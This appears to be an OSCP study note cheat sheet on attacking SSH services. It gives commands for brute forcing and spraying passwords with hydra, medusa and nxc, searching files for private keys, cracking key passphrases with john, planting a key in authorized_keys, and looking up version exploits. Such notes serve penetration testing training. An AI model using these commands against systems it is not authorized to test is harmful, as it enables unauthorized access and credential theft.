# SSH Attacks

## Overview

| # | Attack | Needs | Result |
|---|--------|-------|--------|
| 1 | Password brute force | user list | valid creds |
| 2 | Password reuse / spraying | creds from other services | valid creds |
| 3 | Private key (no passphrase) | `id_rsa` file | login |
| 4 | Encrypted key → crack passphrase | `id_rsa` file | login |
| 5 | File write → `authorized_keys` | write access to a home | login |
| 6 | Version exploits | vulnerable banner | RCE / auth bypass |

## 1. Password brute force

Need a **username** first (SMTP/SMB/Web/`/etc/passwd`/comments).

```shell
# -t 4: higher drops SSH
# -f: stop on hit
hydra -l <user> -P <pass.list> -t 4 -f ssh://<ip>
hydra -L <users.list> -P <pass.list> -t 4 -f ssh://<ip>
hydra -L <users.list> -P <pass.list> -s <port> -t 4 -f ssh://<ip>

medusa -h <ip> -u <user> -P <pass.list> -M ssh -t 4
```

## 2. Password reuse / spraying

```shell
nxc ssh <ip> -u <user.list> -p '<pass>'
nxc ssh <ip> -u <user.list> -p '<pass>' --continue-on-success
```

## 3. Private key (no passphrase)

```shell
chmod 600 id_rsa
ssh -i id_rsa <user>@<ip>
```

1. Find **private** keys (Loot/Web/Shares)

```shell
grep -rlE 'BEGIN (OPENSSH|RSA|EC|DSA) PRIVATE KEY' . 2>/dev/null
find . -name id_rsa -o -name id_ed25519 -o -name '*.ppk' 2>/dev/null
```

`.ppk` is still a **private** key (PuTTY format) → convert, then `ssh -i`:

```shell
puttygen key.ppk -O private-openssh -o id_rsa
```

2. Find the **user** related to the private key

```shell
ssh-keygen -y -f id_rsa # print the public key from the private key
grep -R "AAAA..." /home/*/.ssh/authorized_keys 2>/dev/null # search in authorized_keys
```

3. Hit in `/home/<user>/.ssh/authorized_keys`
4. `ssh -i id_rsa <user>@<ip>`

## 4. Encrypted key → crack passphrase

```shell
ssh2john id_rsa > ssh.hash
john --wordlist=/usr/share/wordlists/rockyou.txt ssh.hash
john --show ssh.hash
```

## 5. File write → `authorized_keys`

If you can write the user's `~/.ssh/` (LFI/Upload/Cron/Writable Home).

1. Generate key pair

```shell
ssh-keygen -t ed25519 -f ~/.ssh/id_ed25519 -N ''
cat ~/.ssh/id_ed25519.pub
```

2. Put the `.pub` key in `authorized_keys`

```shell
mkdir -p /home/<user>/.ssh
echo '<id_ed25519.pub>' >> /home/<user>/.ssh/authorized_keys
chmod 700 /home/<user>/.ssh
chmod 600 /home/<user>/.ssh/authorized_keys
```

3. Login

```shell
ssh -i ~/.ssh/id_ed25519 -o IdentitiesOnly=yes <user>@<ip>
```

## 6. Version exploits

Banner **libssh** (not OpenSSH) → `searchsploit libssh` (auth bypass is libssh, CVE-2018-10933).
OpenSSH version → `searchsploit OpenSSH <ver>` then **read** the EDB.

## Related

- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/22 SSH/SSH|SSH]] — main note
- [[OSCP/TTP/🛰️ Network Services/Service Enumeration & Attacks/22 SSH/SSH Troubleshooting|SSH Troubleshooting]]
- [[OSCP/TTP/🧩 Pre-exploitation/Password Attacks/Index|Index]]
- [[OSCP/TTP/🔀 Lateral Movement/Port Redirection and SSH Tunneling/SSH Tunneling|SSH Tunneling]]
